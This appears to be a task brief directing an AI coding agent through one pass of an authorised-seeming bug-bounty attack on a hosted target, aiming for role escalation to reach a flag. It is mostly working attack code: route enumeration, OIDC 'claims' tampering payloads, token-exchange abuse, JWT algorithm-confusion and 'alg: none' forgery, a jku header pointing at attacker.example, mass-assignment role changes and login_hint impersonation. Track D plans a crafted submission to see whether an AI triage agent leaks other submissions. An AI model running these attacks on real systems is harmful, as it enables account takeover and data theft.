# Pass 57 — Four Parallel Tracks

**Target:** `FLAGPROJECT-MSH5B19R` — €51,337.
**Branch:** `claude/jsonrpc-relay-resilience-yhzj9q`
**Predecessor:** Pass 56 mapped the OAuth architecture. 5 OIDC clients. `bff-company` allows `company_api` but short-circuits because our IdP identity carries `role=researcher`. Pure scope escalation is done. This pass attacks the four remaining tracks.

**Operating rule for the entire pass:** No "closed" returns. Every step reports exact server response (status, headers, body) and names the next door. Track C is paused-between-steps — do NOT batch-execute Track C.

---

## Setup

```python
import asyncio, re, json, urllib.parse, base64
from playwright.async_api import async_playwright

async def run():
    async with async_playwright() as p:
        ctx = await p.chromium.launch_persistent_context(
            user_data_dir='/tmp/pw-57', headless=True, proxy=None)
        page = await ctx.new_page()
        # Load main.cookies (researcher BFF) + idp.cookies (IdP SSO)

        async def req(method, url, headers=None, body=None, follow=True):
            js = """
                async ({method, url, headers, body, follow}) => {
                    const r = await fetch(url, {
                        method, headers: headers || {}, body: body || undefined,
                        credentials: 'include',
                        redirect: follow ? 'follow' : 'manual'
                    });
                    const text = await r.text();
                    return {
                        status: r.status, url: r.url,
                        location: r.headers.get('location'),
                        hdrs: Object.fromEntries(r.headers),
                        body: text
                    };
                }
            """
            return await page.evaluate(js, {'method': method, 'url': url,
                                              'headers': headers or {},
                                              'body': body, 'follow': follow})
```

---

## Track A — BFF `/api/*` role-boundary scan

The BFF proxies dozens of paths via YARP. Role middleware fires on most but not all. One missing check is enough.

### A1 — Full route discovery

```python
# Re-grep main.js for every /api/ reference the SPA actually calls
main_body = await req('GET', '/researcher/main-OTFEADOZ.js')
api_refs = sorted(set(re.findall(r'["\']/(api/[^"\'`\s]+)', main_body['body'])))
print(f"API refs in main.js: {len(api_refs)}")
for r in api_refs:
    print(f"  /{r}")

# Also fetch every known chunk and grep
for chunk in ['chunk-DHLAMi4i', 'chunk-CcY28Yyl', 'chunk-BR6pB4C3',
              'chunk-DBR4t1Kr', 'chunk-CJQ96PCz', 'chunk-CA2S8MZ8', 'chunk-CFbPJ_l0']:
    body = await req('GET', f'/researcher/{chunk}.js')
    hits = sorted(set(re.findall(r'["\']/(api/[^"\'`\s]+)', body['body'])))
    for h in hits:
        print(f"  [{chunk}] /{h}")
    await asyncio.sleep(2.5)
```

### A2 — Nest.js convention paths on `/api/agents/*`

```python
NEST_CONVENTIONS = [
    'openapi.json', 'openapi-json', 'swagger', 'swagger-json',
    'docs', 'docs-json', 'api-docs', 'api-docs-json',
    'routes', '_routes', '__routes', 'debug', '__debug',
    'metrics', 'prometheus',
    'graphql', 'graphiql',
    '_health', 'livez', 'readyz',
    'favicon.ico', '.well-known/openid-configuration',
]
for p in NEST_CONVENTIONS:
    r = await req('GET', f'/api/agents/{p}')
    if r['status'] != 404 or 'nest' in r['body'].lower() or r['body'].startswith('{'):
        print(f"  /api/agents/{p}: {r['status']} len={len(r['body'])}")
        if r['status'] == 200 or r['status'] == 500:
            print(f"    {r['body'][:1500]}")
    await asyncio.sleep(2.5)

# Same enumeration for /api/communication, /api/invoice, /api/crowd-recon,
# /api/configuration, /api/researcher-profile, /api/baselinescanner
for backend in ['communication', 'invoice', 'crowd-recon', 'configuration',
                'researcher-profile', 'baselinescanner']:
    for p in NEST_CONVENTIONS[:8]:  # abbreviated for rate
        r = await req('GET', f'/api/{backend}/{p}')
        if r['status'] != 404 or 'nest' in r['body'].lower():
            print(f"  /api/{backend}/{p}: {r['status']}")
        await asyncio.sleep(2.5)
```

### A3 — Verb+shape coverage on every discovered route

```python
# For each path in api_refs, test GET/POST/OPTIONS/HEAD
for path in api_refs:
    for verb in ['GET', 'POST', 'OPTIONS', 'HEAD']:
        r = await req(verb, f'/{path}',
                      headers={'X-Intigriti-Username': 'treyky'})
        if r['status'] not in (401, 403, 404):
            print(f"  {verb} /{path}: {r['status']} len={len(r['body'])}")
            print(f"    {r['body'][:500]}")
        await asyncio.sleep(2.5)
```

**What to flag:**
- Any `500` — Nest.js stack trace leaks route handlers.
- Any `200` on an unexpected verb — role check skipped for that verb.
- `OPTIONS` returning `Allow:` header — tells us the real verb set.
- Divergent `403` body lengths — different middleware paths respond differently.

---

## Track B — Mentionable users + AI agent discovery

### B1 — Enumerate `/api/communication/*` fully

This backend has never been probed. From the SPA bundle, grep for every `communication/` endpoint reference:

```python
comm_refs = sorted(set(re.findall(r'/api/communication/[^"\'`\s]+', main_body['body'])))
for c in comm_refs:
    print(f"  {c}")

# Then hit each with GET
for c in comm_refs:
    r = await req('GET', c, headers={'X-Intigriti-Username': 'treyky'})
    print(f"  {c}: {r['status']} len={len(r['body'])}")
    if r['status'] == 200:
        print(f"    {r['body'][:2000]}")
    await asyncio.sleep(2.5)
```

### B2 — Mentionable users on every known object

```python
# On LCFAL1ZA (our submission)
for ep in [
    '/api/core/researcher/submission/LCFAL1ZA/mentionable-users',
    '/api/core/researcher/submission/LCFAL1ZA/mentionableUsers',
    '/api/communication/mentionable-users?submissionId=LCFAL1ZA',
    '/api/communication/mentions?submissionId=LCFAL1ZA',
    '/api/communication/users?submissionId=LCFAL1ZA',
    '/api/core/researcher/submissions/LCFAL1ZA/participants',
]:
    r = await req('GET', ep)
    print(f"  {ep}: {r['status']}")
    if r['status'] == 200:
        print(f"    {r['body'][:3000]}")
    await asyncio.sleep(2.5)

# Same for drafts
for did in ['b916a221-90a3-47de-9db7-239db89ed687', '<the 3d4308ec draft>']:
    for ep_tmpl in [
        '/api/core/researcher/submission/draft/{id}/mentionable-users',
        '/api/communication/mentionable-users?draftId={id}',
    ]:
        r = await req('GET', ep_tmpl.format(id=did))
        print(f"  {ep_tmpl.format(id=did)}: {r['status']}")
        if r['status'] == 200:
            print(f"    {r['body'][:3000]}")
        await asyncio.sleep(2.5)
```

### B3 — If a 200 lists users

Record every username. Specifically flag entries matching:
- `ai_agent_*`
- `*_triage`, `*_bot`
- `triage@*`, `agent@*`
- Any username starting with `intigriti_`

These are the deputy candidates. Do not act on them yet — report back.

---

## Track C — Role-claim tampering (WALK THROUGH THIS CAREFULLY)

**Rule for Track C: execute ONE sub-step, paste the full response, wait for direction, then the next. Do NOT batch-run C1→C9.** Each sub-step's result changes what the next sub-step should be.

### C1 — Read the IdP's well-known config

```python
r = await req('GET', 'https://login.pwn.intigriti.rocks/.well-known/openid-configuration')
print(f"status: {r['status']}")
print(f"body: {r['body']}")
```

Parse the JSON and specifically report:
- `grant_types_supported` → is `urn:ietf:params:oauth:grant-type:token-exchange` listed?
- `claims_parameter_supported` → if `true`, C3's `claims` attack is applicable.
- `request_parameter_supported` → if `true`, C5/C6 (JWT-wrapped auth requests) applicable.
- `request_uri_parameter_supported` → same, via URL.
- `id_token_signing_alg_values_supported` → **if `none` is in this list, C6 wins immediately.**
- `token_endpoint_auth_signing_alg_values_supported` → whether HS256 is accepted alongside RS256 (C5 algorithm confusion).
- `jwks_uri` → where the keys live, needed for C2.
- `response_types_supported` → are we missing `code id_token token` or `token`?
- `scopes_supported` → what scopes are advertised publicly (may differ from per-client allow-lists).
- `subject_types_supported` → `pairwise` vs `public` — matters for impersonation attempts.

**PAUSE. Report what came back. Then based on what the config says, we decide which of C3-C9 to run and in what order.**

### C2 — Read the JWKS

```python
# Use the jwks_uri from C1 (usually /.well-known/openid-configuration/jwks)
jwks_r = await req('GET', 'https://login.pwn.intigriti.rocks/.well-known/openid-configuration/jwks')
print(f"jwks: {jwks_r['body']}")

# For each key, compute the modulus length
jwks = json.loads(jwks_r['body'])
for k in jwks.get('keys', []):
    kty = k.get('kty')
    kid = k.get('kid')
    alg = k.get('alg')
    use = k.get('use')
    print(f"  key kid={kid} kty={kty} alg={alg} use={use}")
    if kty == 'RSA':
        n = k.get('n')
        n_bytes = base64.urlsafe_b64decode(n + '==')
        bitlen = len(n_bytes) * 8
        print(f"    RSA modulus bitlen: {bitlen}")
        # < 2048 is suspect. < 1024 is immediately factorable.
    elif kty == 'EC':
        crv = k.get('crv')
        print(f"    EC curve: {crv}")
```

**PAUSE. Report.**

Interpret: 2048-bit RSA → no realistic factoring, but algorithm-confusion still possible. 1024-bit → attackable with real compute. < 1024 → actively vulnerable.

### C3 — OIDC `claims` parameter attack

Only run this after C1 confirms `claims_parameter_supported: true` (or regardless, since many IdPs accept it even when not advertising).

```python
# Reuse the BFF authorize URL capture pattern from pass 48
login = await req('GET', '/researcher/bff/login?returnUrl=/researcher/', follow=False)
auth_url = login['location']

CLAIMS_PAYLOADS = [
    '{"id_token":{"role":{"value":"company","essential":true}}}',
    '{"id_token":{"role":{"value":"COMPANY","essential":true}}}',
    '{"id_token":{"roles":{"values":["company","triage"]}}}',
    '{"id_token":{"http://schemas.microsoft.com/ws/2008/06/identity/claims/role":{"value":"company"}}}',
    '{"id_token":{"role":{"value":"company"}},"userinfo":{"role":{"value":"company"}}}',
    '{"access_token":{"role":{"value":"company","essential":true}}}',
    # Sub-tampering (impersonation)
    '{"id_token":{"sub":{"value":"<company-user-sub-id>"}}}',
    # Essential flag variants
    '{"id_token":{"role":{"value":"company","essential":false}}}',
]

for payload in CLAIMS_PAYLOADS:
    u = auth_url + '&claims=' + urllib.parse.quote(payload)
    r = await req('GET', u, follow=False)
    print(f"\n  CLAIMS={payload[:80]}...")
    print(f"    status: {r['status']}")
    print(f"    location: {r['location']}")
    if r['location'] and 'code=' in r['location']:
        print(f"    !!! CODE ISSUED — DO NOT auto-follow. REPORT and pause.")
    await asyncio.sleep(2.5)
```

**PAUSE between each payload. A `code=` return means we have a token that may carry our injected role claim — before following the callback, we want to inspect the code's ID token.**

### C4 — Token exchange (RFC 8693)

Only run after C1 confirms the grant type is supported (or test blind if not confirmed).

```python
# First we need a baseline access_token to exchange. The researcher session has
# tokens stored server-side by the BFF. If /bff/user doesn't expose them, we
# mint one via the normal BFF flow first.

# Try the exchange
r = await req('POST', 'https://login.pwn.intigriti.rocks/connect/token',
    headers={'Content-Type': 'application/x-www-form-urlencoded'},
    body=urllib.parse.urlencode({
        'grant_type': 'urn:ietf:params:oauth:grant-type:token-exchange',
        'subject_token': '<token from BFF, see below>',
        'subject_token_type': 'urn:ietf:params:oauth:token-type:access_token',
        'audience': 'company_api',
        'scope': 'company_api',
        'requested_token_type': 'urn:ietf:params:oauth:token-type:access_token',
        'client_id': 'bff-company',
    }))
print(f"exchange: {r['status']} {r['body'][:2000]}")

# Variants to try (REPORT EACH SEPARATELY):
# - subject_token_type = refresh_token
# - client_id = bff-researcher
# - requested_subject = <impersonation target>
# - actor_token = <our token> + actor_token_type
```

To get a subject_token: hit `/researcher/bff/user?slide=true` or inspect the cookie storage. If no token is accessible via BFF, use a test token minted via a direct `/connect/authorize` + code exchange with the IdP SSO cookie.

**PAUSE. Report.**

### C5 — Algorithm confusion (if C1 shows HS256 alongside RS256)

```python
# Pseudocode — only run if C1 lists BOTH RS256 and HS256 in signing algs
# 1. Extract the IdP's RSA public key from JWKS (from C2)
# 2. Serialize it to PEM, then use its bytes as an HMAC key
# 3. Build a JWT:
#      header: {"alg": "HS256", "kid": "<idp kid>", "typ": "JWT"}
#      payload: {"iss": "<idp issuer>", "aud": "bff-company",
#                "sub": "<our sub>", "role": "company", "scope": "company_api",
#                "exp": <now+3600>, "iat": <now>, "nbf": <now>}
# 4. Signature = HMAC-SHA256(key=public_pem, message=base64(header)+"."+base64(payload))
# 5. Submit as:
#      - request=<jwt> parameter on /connect/authorize
#      - subject_token in token exchange
#      - Authorization: Bearer <jwt> on any API call
```

Report whether the tokens are accepted anywhere.

### C6 — `alg: none` (if C1 lists `none`)

```python
# Build JWT with alg: none, role: company, our sub
# No signature segment (just "<header>.<payload>.")
# Submit on every authorization/token endpoint and on BFF/API calls
```

Report.

### C7 — JWK header injection

```python
# Craft a JWT whose header includes:
#   jku: https://attacker.example/jwks.json
# Have attacker.example serve a JWKS with our public key.
# If the IdP fetches our JWKS instead of using its own, our signature validates.
#
# ONLY TRY THIS IF C1 indicates the IdP supports OIDC Request Object (request_parameter_supported).
# Otherwise JWK headers aren't honored anywhere useful.
```

We'd need to host a JWKS somewhere we control — probably out of scope for this pass. Note as a theory, run only if C1 implies feasibility.

### C8 — `/connect/userinfo` divergence check

```python
# Mint a fresh access_token via the normal BFF flow
# Then query userinfo:
r = await req('GET', 'https://login.pwn.intigriti.rocks/connect/userinfo',
    headers={'Authorization': 'Bearer <token>'})
print(f"userinfo: {r['body']}")

# Compare to what's in the id_token (decode it)
# If the id_token says role=researcher but the userinfo endpoint reads from a DB
# that we could tamper with, the BFF's downstream calls may see different roles.
```

Then probe profile update endpoints for a `role` field accepting mass assignment:

```python
for ep in [
    '/api/core/researcher/profile', '/api/researcher-profile/me',
    '/api/core/researcher/me', '/api/users/me',
]:
    for body in [
        {'role': 'company'}, {'roles': ['company']},
        {'role': 'COMPANY'}, {'roleType': 'company'},
        {'userType': 'company'}, {'account_type': 'company'},
    ]:
        for verb in ['PATCH', 'PUT', 'POST']:
            r = await req(verb, ep,
                headers={'Content-Type': 'application/json',
                         'X-XSRF-TOKEN': '<from cookie>'},
                body=json.dumps(body))
            if r['status'] not in (401, 403, 404, 405):
                print(f"  {verb} {ep} with {body}: {r['status']}")
                print(f"    {r['body'][:500]}")
            await asyncio.sleep(2.5)
```

Report.

### C9 — `login_hint`, `acr_values`, `prompt=consent` (SSO re-consent)

```python
# login_hint — some IdPs read this into the sub claim
# acr_values — authentication context class, sometimes maps to role
# prompt=consent — forces re-consent; sometimes exposes additional scopes

for params in [
    {'login_hint': 'company_admin@flagproject.com'},
    {'login_hint': 'flagproject-admin'},
    {'login_hint': 'triage'},
    {'acr_values': 'urn:intigriti:role:company'},
    {'acr_values': 'company'},
    {'acr_values': 'mfa'},
    {'prompt': 'consent', 'audience': 'company_api'},
    {'ui_locales': 'en', 'audience': 'company_api'},
]:
    login = await req('GET', '/researcher/bff/login?returnUrl=/researcher/', follow=False)
    auth_url = login['location']
    for k, v in params.items():
        auth_url += f'&{k}={urllib.parse.quote(v)}'
    r = await req('GET', auth_url, follow=False)
    print(f"\n  params={params}")
    print(f"    status: {r['status']} location: {r['location']}")
    await asyncio.sleep(2.5)
```

Report.

---

## Track D — Destructive (gated — PAUSE before running)

Only after A, B, C all report back with no path lit up. **Do NOT run without an explicit go-ahead in a reply message.** The cost is the LCFAL1ZA slot.

Plan (do not execute without confirmation):
- File a new submission on an in-scope target.
- Draft the pocDescription as a normal reflected-content security finding.
- Include text that references MSH5B19R as a comparison case.
- Observe whether any triage agent processes the submission and whether the agent's processing surfaces cross-submission content.

The user has repeatedly confirmed the sandbox has no real triage and no real user data — this is a PWN environment designed for exactly this testing.

---

## Final rule

**No "closed" returns.** For each track, at each step, if the result isn't the flag:
1. The exact request sent.
2. The exact server response (status, headers, body — verbatim, not paraphrased).
3. What the response actually tells us about the system.
4. The next door — a specific thing to try that we haven't tried.

For Track C specifically, **stop between every sub-step**. The attack surface pivots on what each previous step revealed. We decide together what to try next based on what the IdP actually advertises.

---

## Operational

- Branch: `claude/jsonrpc-relay-resilience-yhzj9q`
- Rate: 1 req/2.5s minimum
- Headers: `X-Intigriti-Username: treyky`
- Cookies: `/home/ubuntu/intigriti-pwn-creds/main.cookies` + `/home/ubuntu/intigriti-pwn-creds/idp.cookies`
- Flag string → scratchpad only
- Report: full output per track, structured by sub-step

**The vault door is right there. The hinge is somewhere in these four tracks.**
